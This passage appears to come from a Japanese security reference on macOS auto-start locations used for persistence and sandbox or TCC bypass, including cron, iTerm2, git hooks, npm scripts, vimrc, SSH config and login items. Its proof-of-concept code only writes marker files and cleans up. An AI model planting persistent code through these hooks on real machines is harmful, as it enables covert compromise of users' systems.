defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

この設定は`/Users/$USER/Library/Preferences/com.apple.loginwindow.plist`に保存されます

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

削除するには:

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

rootユーザーのものは **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`** に保存されています

## <span class="translation-source-anchor" id="conditional-sandbox-bypass"></span>条件付きサンドボックス回避

> [!TIP]
> ここでは、**サンドボックスの回避**に役立つ開始場所を紹介します。**ファイルに書き込む**だけで何かを実行でき、特定の**プログラムがインストールされていること、「一般的ではない」ユーザー**の操作や環境など、**あまり一般的でない条件を想定**しています。

### cron

**解説**: [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- サンドボックスの回避に有効: [✅](https://emojipedia.org/check-mark-button)
  - ただし、`crontab`バイナリを実行できる必要があります
  - またはrootであること
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-7"></span>場所

- **`/usr/lib/cron/tabs/`**
  - 直接書き込むにはroot権限が必要です。`crontab <file>`を実行できる場合はroot権限は不要です
  - **トリガー**：インストール済みの crontab に設定されたスケジュール。`at` と `periodic` は、以下で説明する別の仕組みです。

#### <span class="translation-source-anchor" id="description--exploitation-7"></span>説明と悪用方法

次のコマンドで**現在のユーザー**の cron ジョブを一覧表示します：

```bash
crontab -l
```

システムの cron デーモン用 launchd plist には、`QueueDirectories` エントリーとして `/usr/lib/cron/tabs` が指定されています。ここにインストール済みのユーザー crontab が保存されています。他のユーザーの crontab を調べるには root 権限が必要です：

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

使い捨てアカウントでは、`crontab` を使ってマーカーのみのユーザー cron エントリーをインストールし、実行を確認した後に削除できます。`crontab <file>` を実行すると**アカウントの既存 crontab 全体が置き換えられる**ため、使い捨てアカウントでない場合は、保存してから復元してください：<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

解説：[https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- サンドボックスの回避に有用：[✅](https://emojipedia.org/check-mark-button)
- TCC の回避：[✅](https://emojipedia.org/check-mark-button)
  - iTerm2 は以前、TCC のアクセス許可を付与していた

#### <span class="translation-source-anchor" id="locations-2"></span>場所

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **トリガー**：対象フォルダーにある実行可能な Python API スクリプトとともに iTerm2 を起動する
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **トリガー**：iTerm2 を起動する。AppleScript の起動フックについては別途説明されています
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **トリガー**：ペイロードを呼び出すコマンドまたは初期テキストが設定されたプロファイルでセッションを作成する

#### <span class="translation-source-anchor" id="description--exploitation-8"></span>説明と悪用方法

[現行の iTerm2 Python API ガイド](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts)では、`~/Library/Application Support/iTerm2/Scripts/AutoLaunch` 内の自動実行される**Python**スクリプトについて説明されています。このフォルダー内の任意の実行可能な `.sh` ファイルが実行されるとは記載されていません。使い捨てアカウントで、これを `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py` として保存します：

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

[現行の iTerm2 AppleScript ガイド](https://iterm2.com/documentation-scripting.html)では、別途 `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt` について説明されています。最新のフォルダーが存在しない場合は、旧形式の `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt` が代わりに使われます。マーカーのみの AppleScript は次のとおりです：

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

これらのスクリプト例は iTerm2 のドキュメントと照合しましたが、実行中のデスクトップセッションでは実行していません。使い捨てアカウントでテストした後、テスト用スクリプトと、それぞれ `/tmp/ht-iterm-autolaunch-marker` または `/tmp/iterm2-autolaunchscpt` を削除してください。

**`~/Library/Preferences/com.googlecode.iterm2.plist`** にある iTerm2 の環境設定では、プロファイルのコマンドまたは初期テキストを指定できます。後者はセッションに入力されます。実行されるかどうかは、それをシェルが解釈するかに依存します。[iTerm2 のプロファイルに関するドキュメント](https://iterm2.com/documentation-preferences-profiles-general.html)では、そのプロファイルで新しいセッションを作成したときに実行されるコマンドについて説明されています。

この設定は iTerm2 の設定画面で構成できます：

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

そして、そのコマンドは環境設定に反映されています:

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

安全に評価するには、iTerm2の設定で選択したプロファイルを確認するか、その設定ファイルのコピーを読み取ってください。稼働中のプロファイルで`Initial Text`を変更するとユーザーのセッションに影響するため、調査用Macでは設定を変更していません。

### xbar

解説: [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- サンドボックスのバイパスに有用: [✅](https://emojipedia.org/check-mark-button)
  - ただし、xbarがインストールされている必要があります
- TCCのバイパス: [✅](https://emojipedia.org/check-mark-button)
  - アクセシビリティの許可を要求します

#### <span class="translation-source-anchor" id="location-8"></span>場所

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **トリガー**: xbarの実行時

#### <span class="translation-source-anchor" id="description-1"></span>説明

人気のプログラム[**xbar**](https://github.com/matryer/xbar)がインストールされている場合、**`~/Library/Application\ Support/xbar/plugins/`** にシェルスクリプトを書き込むと、xbarの起動時に実行されます:<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**解説**: [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- サンドボックスのバイパスに有用: [✅](https://emojipedia.org/check-mark-button)
  - ただし、Hammerspoonがインストールされている必要があります
- TCCのバイパス: [✅](https://emojipedia.org/check-mark-button)
  - アクセシビリティの許可を要求します

#### <span class="translation-source-anchor" id="location-9"></span>場所

- **`~/.hammerspoon/init.lua`**
  - **トリガー**: Hammerspoonの実行時

#### <span class="translation-source-anchor" id="description-2"></span>説明

[**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon)は、**macOS**向けの自動化プラットフォームとして機能し、操作に**LUAスクリプト言語**を活用します。特筆すべき点として、AppleScriptコード全体の統合やシェルスクリプトの実行に対応しており、スクリプト機能を大幅に強化できます。<sup>[[13]](#references)</sup>

このアプリは`~/.hammerspoon/init.lua`という単一のファイルを探し、起動するとそのスクリプトを実行します。

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- サンドボックスの回避に有用: [✅](https://emojipedia.org/check-mark-button)
  - ただし、BetterTouchToolがインストールされている必要があります
- TCCの回避: [✅](https://emojipedia.org/check-mark-button)
  - オートメーション、ショートカット、アクセシビリティのアクセス許可を要求します

#### <span class="translation-source-anchor" id="location-10"></span>場所

- 有効なBetterTouchToolプリセットから**すでに参照されている**スクリプトファイル、またはそのプリセットの`~/Library/Application Support/BetterTouchTool/`内にある設定ファイル。正確なスクリプトのパスは、プリセットの設定方法によって異なります。

[BetterTouchToolのアクションリファレンス](https://docs.folivora.ai/docs/actions/action-definitions/)には、シェルスクリプトアクションとバックグラウンドコマンドアクションが記載されています。設定されたキーボード、マウス、タッチ、ウィジェット、その他のイベントは、該当するプリセットが有効な間に発生する必要があります。[トリガーのガイド](https://docs.folivora.ai/docs/configuration/new-trigger/)で、この組み合わせを確認できます。アプリケーションサポートディレクトリ内の任意のファイルがトリガーになるわけではありません。外部の書き込み可能なスクリプトを読み込むようすでに設定されたアクションは、書き込みから実行につながる対象をより限定できます。コードはBetterTouchToolを使用するユーザーのアカウントで実行され、実際に付与されたmacOSのアクセス許可に従います。調査用Macの`/Applications`にはBetterTouchToolがなかったため、プリセットの変更やローカルでの実行は行っていません。

### Alfred

- サンドボックスの回避に有用: [✅](https://emojipedia.org/check-mark-button)
  - ただし、Alfredがインストールされている必要があります
- TCCの回避: [✅](https://emojipedia.org/check-mark-button)
  - オートメーション、アクセシビリティ、さらにはフルディスクアクセスのアクセス許可も要求します

#### <span class="translation-source-anchor" id="location-11"></span>場所

- インストール済みのAlfredワークフローから**すでに参照されている**スクリプトまたはファイル、あるいはユーザーが設定した`Alfred.alfredpreferences`ディレクトリ内のそのワークフロー。環境設定ディレクトリは同期されている場合があり、すべての環境で共通の固定パスがあるわけではありません。

[Alfredのワークフローガイド](https://www.alfredapp.com/help/workflows/)では、Powerpackが必要なことと、UIを使ったインストール方法が説明されています。インストール済みワークフローのホットキー、キーワード、またはその他の設定済みトリガーが実行される必要があります。[Alfredのホットキーの例](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/)では、スクリプトアクションが紹介されています。[Alfredの環境変数リファレンス](https://www.alfredapp.com/help/workflows/script-environment-variables/)では、選択された環境設定のパスが`alfred_preferences`として公開されています。未登録のワークフローファイルを任意のディレクトリに置いても、インストールまたは実行されるとは限りません。コードは、サインイン中の Alfred ユーザーとして、そのユーザーに付与された実際の macOS 権限で実行されます。調査用 Mac の `/Applications` に Alfred が見つからなかったため、この方法はドキュメントのみをもとに評価しました。

### <span class="translation-source-anchor" id="raycast-script-commands-and-extension-refresh"></span>Raycast のスクリプトコマンドと拡張機能の更新

- **書き込み先：** Raycast の「設定」→「スクリプトコマンド」で**すでに追加済みの**ディレクトリにある実行可能なスクリプト。Raycast は、新しく作成した任意のディレクトリをスキャンしません。ディレクトリの登録については[Raycast のスクリプトコマンドガイド](https://manual.raycast.com/script-commands)に記載されています。
- **トリガーと実行ユーザー：** ユーザーがインデックス済みのコマンドを実行する、設定済みのホットキーまたはフォールバックが実行する、あるいは設定した `inline`スクリプトを Raycast が `@raycast.refreshTime` に従って更新します。スクリプトは、サインイン中の Raycast ユーザーとして、そのインタープリターを通じて実行されます。[上流のメタデータリファレンス](https://github.com/raycast/script-commands#metadata)では、自動更新はインラインコマンドに限られており、[Raycast の拡張機能マニフェスト](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md)では別途、インストール済みの `no-view` または `menu-bar` 拡張機能コマンドに対して `interval` がサポートされています。通常のスクリプトコマンドを追加しただけでは、定期実行されません。

スクリプトディレクトリを登録した使い捨てアカウントで使う、マーカーのみのインラインスクリプトの例：

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

登録済みのディレクトリに保存して実行可能にし、Raycast に更新させます。その後、このファイルと `/tmp/ht-raycast-refresh-marker` を削除します。調査用 Mac では、通常の `/Applications` という名前で Raycast が見つからなかったため、これはドキュメントに基づくものであり、ローカルでは実行していません。アクセシビリティ、オートメーション、ファイルへのアクセス権は、引き続き macOS の許可プロンプトに従います。

### <span class="translation-source-anchor" id="visual-studio-code-automatic-workspace-tasks"></span>Visual Studio Code のワークスペース自動タスク

- **書き込み先：** ユーザーが開くワークスペース内の `.vscode/tasks.json`。
- **トリガー：** VS Code でそのワークスペースを開くこと。ただし、フォルダーが信頼されて**おり、** 自動タスクが許可されている場合に限ります。信頼されていないワークスペースでは自動タスクは実行されません。既定の設定では、最初の自動実行の前にユーザーに確認します。[VS Code のタスクに関するドキュメント](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior)と[ワークスペースの信頼に関するドキュメント](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust)では、両方の条件について説明されています。
- **実行ユーザー：** 設定されたタスクプロセスを通じて、VS Code ユーザーのアカウントで実行されます。これはアプリケーション固有の実行であり、ログイン時の永続化ではありません。

**新しい使い捨てワークスペース**に、マーカーのみの次のタスクを `.vscode/tasks.json` に配置します：

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

信頼済みのワークスペースを開いて自動タスクを許可した後、`.autostart-task-ran` があることを確認します。後片付けとして、タスクエントリとマーカーを削除してください。**これは Microsoft のドキュメントおよびインストール済みの VS Code 1.139.1 バンドルに照らして確認済みですが、現在のデスクトップセッションでは実行していません。**

### <span class="translation-source-anchor" id="chrome-native-messaging-hosts"></span>Chrome のネイティブメッセージングホスト

- **書き込み先：** 現在のユーザー用の `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json`、または全ユーザー用の `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json`（書き込みには管理者権限が必要）。ChromiumとChrome for Testingではディレクトリが異なります。詳しくは[Chromeの現行パス一覧](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location)をご覧ください。
- **トリガー：** `nativeMessaging`権限を持つインストール済みのChrome拡張機能が、マニフェストに記載されたホスト名を正確に指定して`chrome.runtime.connectNative()`または`chrome.runtime.sendNativeMessage()`を呼び出します。その後、Chromeはホスト実行ファイルを起動します。Chromeを開いただけで任意の新しいネイティブホストが実行されることはありません。呼び出し元の拡張機能がない状態でマニフェストを作成しても何も起きません。このハンドシェイクについては、[Chromeのネイティブメッセージングガイド](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging)で説明されています。
- **実行時のID：** Chromeユーザーのアカウントです。マニフェストには実行ファイルの絶対パスを指定し、呼び出し元の拡張機能のオリジンを明示的に許可する必要があります。

使い捨てのブラウザーアカウントとテスト用拡張機能を使うと、次の2つのファイルで書き込みから実行に至る仕組みを確認できます。マニフェストのファイル名は`name`と一致させ、`TEST_EXTENSION_ID`は拡張機能の実際のIDに置き換えてください。

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

このJSONを`~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json`として保存します。マニフェストの`path`に指定する、マーカーを書き込むだけの実行ファイルには、次の内容を記述できます。

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

テスト用拡張機能がサービスワーカーまたは拡張機能のページから`chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})`を呼び出した後、マーカーがホストの起動を示します。この最小限のホストは、Chromeの長さプレフィックス付き応答プロトコルを実装していないため、マーカーの書き込み後に拡張機能でメッセージングエラーが報告される場合があります。後片付けとして、テスト用マニフェスト、ホスト、マーカーを削除してください。macOS 26.5.2ではChromeアプリと両方のマニフェストディレクトリが存在しましたが、**有効なChromeプロファイルは変更も使用もしていません**。

### <span class="translation-source-anchor" id="karabiner-elements-key-event-commands"></span>Karabiner-Elementsのキーイベントコマンド

- **書き込み先：** Karabiner-Elementsがインストールされ、実行中のアカウントにある`~/.config/karabiner/karabiner.json`。[Karabinerのファイル配置ガイド](https://karabiner-elements.pqrs.org/docs/json/location/)によると、アプリはこのファイルを監視し、書き込み後に再読み込みします。`assets/complex_modifications`内のJSONファイルはインポート可能なプリセットにすぎず、そこにファイルを書き込んだだけではルールは有効になりません。
- **トリガー：** ルールが有効になった後の、設定されたキーイベントです。[`to.shell_command`のリファレンス](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/)ではコマンドの実行について説明しています。ログイン時やファイル書き込みのたびにコードが実行されるわけではありません。
- **実行時のID：** Karabinerのユーザープロセスを実行しているログインユーザーです。Karabiner自体へのアクセス許可やTCCアクセスの有無は、アプリとバージョンによって異なります。

使い捨てのテストアカウントで、選択したプロファイルの`complex_modifications.rules`配列にこのルールオブジェクトを追加し、`karabiner.json`内のほかの設定は維持してください。F18を押すと無害なマーカーが作成されます。その後、このルールとマーカーを削除してください。通常の入力キーとの置き換えを避けるため、F18を選んでいます。

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

macOS 26.5.2のテスト機では`/Applications`にKarabiner-Elementsがインストールされていなかったため、これはローカルで実行した結果ではなく、ドキュメントに基づくPoCです。

### <span class="translation-source-anchor" id="git-hooks-in-a-local-repository"></span>ローカルリポジトリのGitフック

- **書き込み先：** `<repo>/.git/hooks/post-checkout`のような実行可能なフックです。`core.hooksPath`がすでに設定されている場合は、代わりにその設定済みディレクトリを使用してください。通常の追跡対象ソースファイルとしてコミットされたフックは、クローンに自動的にインストールされません。
- **トリガー：** 対応するGit操作です。たとえば、`post-checkout`は`git checkout`または`git switch`の後に実行され、クローンやワークツリーの作成後にも実行される場合があります。[Gitのフックリファレンス](https://git-scm.com/docs/githooks)には、イベントと実行ビットの要件が記載されています。[`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath)を使うと、検索先のディレクトリを変更できます。
- **実行時のID：** Gitを実行するアカウントです。リポジトリで実際に使用されるフックディレクトリに対して実行者が書き込み権限を持ち、後にユーザーが該当するGit操作を実行した場合にのみ、フックが実行されます。

このマーカーを書き込むだけのPoCでは、完全に使い捨てのリポジトリを作成し、フックを1つインストールしてブランチを切り替えます。macOS 26.5.2上のApple Git 2.50.1で正常に実行されました。

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="npm-lifecycle-scripts-in-a-project"></span>プロジェクト内のnpmライフサイクルスクリプト

- **書き込み先:** 書き込み可能なプロジェクトの `scripts` マップ（`package.json` 内）、またはユーザーがライフサイクルスクリプトを実行する、インストール済みの依存パッケージ。これは開発ワークフローのフックであり、ディレクトリを開いただけで実行されるものではありません。
- **トリガーと実行ユーザー:** ライフサイクルスクリプトを許可した状態で後から `npm install` または `npm ci` を実行すると、npmを実行したユーザーとして `preinstall`、`install`、`postinstall` が実行されます。通常の `npm run <name>` でも、対応する `pre<name>` と `post<name>` スクリプトが実行されます。[npmのライフサイクルに関するリファレンス](https://docs.npmjs.com/cli/v11/using-npm/scripts)にイベントの一覧がありますが、[`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts)を使うと、インストール時のライフサイクルスクリプトを抑制できます。バージョンやポリシーの設定によって許可される内容が変わる場合があるため、対象となるnpmのバージョンを確認してください。

このマーカーのみのPoCは、使い捨ての空のディレクトリでローカルのnpmを使って実行しました。依存関係のダウンロードやユーザーのプロジェクトの変更は行いません。

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

これはPythonインタープリターの起動ファイルとは異なります。npmの場合、該当するインストールまたは実行アクションが必要ですが、Pythonの `site` コードは通常のインタープリター呼び出し時に読み込まれることがあります。汎用の `Makefile` ターゲットやビルドタスク定義も同様に、ユーザーまたは設定済みのツールによるターゲットの呼び出しが必要です。OSの独立した自動起動経路ではありません。

### <span class="translation-source-anchor" id="vim-startup-configuration"></span>Vimの起動設定

- **書き込み先:** Vimを起動するユーザーの `~/.vimrc`（またはVimの初期化順序で選択される別の起動ファイル）。[Vimの起動に関するリファレンス](https://vimhelp.org/starting.txt.html)では、このファイルと `VIMINIT`/`EXINIT` による上書きについて説明しています。
- **トリガー:** この設定を読み込む、以降の通常のVim起動。Vimの `-u NONE` はユーザーのvimrcを読み込みません。これはエディター固有の実行であり、OSのログイントリガーではありません。
- **実行ユーザー:** Vimを使用するユーザーのアカウント。

次の分離されたPoCは、macOSの `/usr/bin/vim` で実行しました。実際のVim設定や開いているドキュメントには書き込みません。

```bash
lab=$(mktemp -d)
printf 'call writefile(["ran"], "%s/marker")\n' "$lab" > "$lab/.vimrc"
env -u VIMINIT -u EXINIT HOME="$lab" /usr/bin/vim -c 'qa!' >/dev/null 2>&1
test -e "$lab/marker" && echo 'vimrc fired'
rm -r "$lab"
```

Neovimには別個のユーザー設定パス `$XDG_CONFIG_HOME/nvim/init.lua` または `init.vim` があり、[起動ドキュメント](https://neovim.io/doc/user/starting/)に従って `plugin/` ランタイムディレクトリ内のスクリプトも読み込みます。テストに使用したmacOS 26.5.2マシンにはNeovimがインストールされていなかったため、このバリエーションはそこで実行していません。

### <span class="translation-source-anchor" id="ssh-client-configuration-commands"></span>SSHクライアント設定コマンド

- **書き込み先:** `~/.ssh/config`、またはそこからすでに読み込まれている別のファイル。これは**クライアント**側の設定ファイルであり、後述するサーバー側の `~/.ssh/rc` とは別のものです。
- **トリガー:** 条件に一致する `ssh` の呼び出し。`Match exec` は、クライアントが設定を評価する際にローカルコマンドを実行します。接続せずに設定を出力する `ssh -G` の場合も同様です。`ProxyCommand` は、クライアントが条件に一致する接続を確立するときに実行されます。`LocalCommand` は接続に成功した後にのみ実行され、`PermitLocalCommand yes` が必要です（既定値は `no`）。これらは実行タイミングと前提条件が異なり、設定を書き込んだだけでは実行されません。上流の[OpenSSH `ssh_config(5)`](https://github.com/openssh/openssh-portable/blob/master/ssh_config.5)を参照してください。
- **実行ユーザー:** `ssh` を実行するローカルユーザー。条件に一致するホスト、適用される設定ファイル、および必要な接続が必要です。`ssh -F` で別の設定ファイルを指定できます。

このマーカーのみのPoCは、macOS 26.5.2上のApple製SSHクライアントで実行しました。`-G` を使うと、ネットワーク接続を行ったり、ユーザーの実際のSSH設定を読み込んだりせずに `Match exec` を実行できます。

```bash
lab=$(mktemp -d)
cat > "$lab/config" <<EOF
Match host example.invalid exec "/usr/bin/touch $lab/marker"
    User nobody
EOF
ssh -G -F "$lab/config" example.invalid >/dev/null
test -e "$lab/marker" && echo 'Match exec fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="debugger-initialization-files"></span>デバッガーの初期化ファイル

- **書き込み先:** `~/.lldbinit`、または優先度の高いアプリケーション固有のファイル（`~/.lldbinit-lldb`など）。LLDBはデバッガーの起動時に、そのうち1つを読み込みます。カレントディレクトリにある`.lldbinit`はデフォルトでは**実行されません**。ユーザーが`target.load-cwd-lldbinit`を有効にするか、`--local-lldbinit`を指定する必要があります。[LLDBのマニュアル](https://lldb.llvm.org/man/lldb.html)を参照してください。
- **トリガーと実行ユーザー:** ユーザーが`--no-lldbinit`を指定せずにLLDBを起動すると、コマンドはそのユーザーとして実行されます。プロジェクトを開いただけでは、プロジェクトの`.lldbinit`が実行されるとは限りません。

以下のマーカーのみを使ったテストは、ホームディレクトリと作業ディレクトリを分離して、macOS 26.5.2上のLLDBで実行しました。

```bash
lab=$(mktemp -d)
printf 'script open("%s/marker", "w").write("ran")\n' "$lab" > "$lab/.lldbinit"
(cd "$lab" && HOME="$lab" lldb -b -o quit >/dev/null)
test -e "$lab/marker" && echo 'lldbinit fired'
rm -r "$lab"
```

**GDB**については、[上流の起動時ドキュメント](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html)に、macOSでは`$HOME/Library/Preferences/gdb/gdbinit`、続いて`~/.gdbinit`が記載されています。カレントディレクトリにある`.gdbinit`には[自動読み込みの安全なパス](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html)が適用され、`-nx`/`-nh`を指定すると初期化ファイルの読み込みが抑止されます。テスト用のMacにはGDBがインストールされていなかったため、この方法はローカルでは実行していません。

### SSHRC

解説: [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- サンドボックスの回避に有効: [✅](https://emojipedia.org/check-mark-button)
  - ただし、SSHを有効にして使用する必要があります
- TCCの回避: [✅](https://emojipedia.org/check-mark-button)
  - SSHを使ってFDAアクセスを取得

#### <span class="translation-source-anchor" id="location-12"></span>場所

- **`~/.ssh/rc`**
  - **トリガー**: SSHでログイン
- **`/etc/ssh/sshrc`**
  - root権限が必要
  - **トリガー**: SSHでログイン

> [!CAUTION]
> SSHを有効にするにはフルディスクアクセスが必要です:
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### <span class="translation-source-anchor" id="description--exploitation-9"></span>説明と悪用方法

デフォルトでは、`/etc/ssh/sshd_config`に`PermitUserRC no`が設定されていない限り、ユーザーが**SSHでログインすると**、スクリプト **`/etc/ssh/sshrc`** と **`~/.ssh/rc`** が実行されます。<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="login-items"></span>**ログイン項目**

解説: [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- サンドボックスの回避に有用: [✅](https://emojipedia.org/check-mark-button)
  - ただし、引数を指定して `osascript` を実行する必要があります
- TCCの回避: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations-3"></span>場所

- **登録済みのログイン項目ヘルパーアプリ:** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app`（一般的なバンドル内の場所）。
  - **起動の契機:** 登録時にヘルパーがただちに起動する場合があります。その後は、承認されていれば、ユーザーがログインするたびに起動します。
- **登録済みのバンドル内エージェント／デーモン:** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` または `Contents/Library/LaunchDaemons/<name>.plist`。
  - **起動の契機:** 承認済みのエージェントは、登録時およびその後のログイン時に起動する場合があります。承認済みのデーモンは起動時に起動します。デーモンには管理者の承認が必要です。

#### <span class="translation-source-anchor" id="description-3"></span>説明

**システム設定 → 一般 → ログイン項目と機能拡張**では、ユーザーがログイン項目とバックグラウンド項目を確認できます。macOS 13以降では、バンドル内のログイン項目、launch agent、launch daemonを登録するために [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) が提供されています。その [`register()` の動作](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29)は、種類と承認状態によって異なります。**ヘルパーをアプリのバンドルに書き込むだけでは、新しいログイン項目として登録されません。** 一方、すでに登録済みのヘルパー実行ファイルが書き込み可能な場合、その実行ファイルを変更すると、再登録なしで次回の起動に影響する可能性があります。まず実際のパスとコード署名の検証を確認してください。

以下は、Mac上のバンドル内ヘルパーを読み取り専用で探す方法です。いずれも登録や起動は行いません。

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

バンドル内のlaunch plistでは、`BundleProgram`を**アプリのバンドルルートからの相対パスとして**解決します（例: `Contents/MacOS/Helper`）。これは[AppleのService Management移行ガイド](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos)の指定どおりです。調査用Macで読み取り専用の`/Applications`インベントリを実行したところ、バンドル内ヘルパーのエントリが14件、`BundleProgram`の宣言が5件見つかりました。5件すべてのターゲットを解決でき、そのうち2件はユーザーによる書き込みが可能でした。この確認によって、いずれかのヘルパーが登録済み、有効、署名検証後に実行可能、またはサンドボックスから到達可能であることが**立証されるわけではありません**。`sfltool dumpbtm`はこのMac上で名前付きレコードを150件表示しましたが、これは調査の補助であり、すべてのレコードが実行中であることを示すテストではありません。

古いログイン項目はAppleイベント経由でも管理できます。コマンドラインから一覧表示、追加、削除が可能ですが、追加するとユーザーの永続的なログイン設定が変更され、オートメーションの承認が必要になる場合があります。<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
osascript -e 'tell application "System Events" to delete login item "itemname"'
```

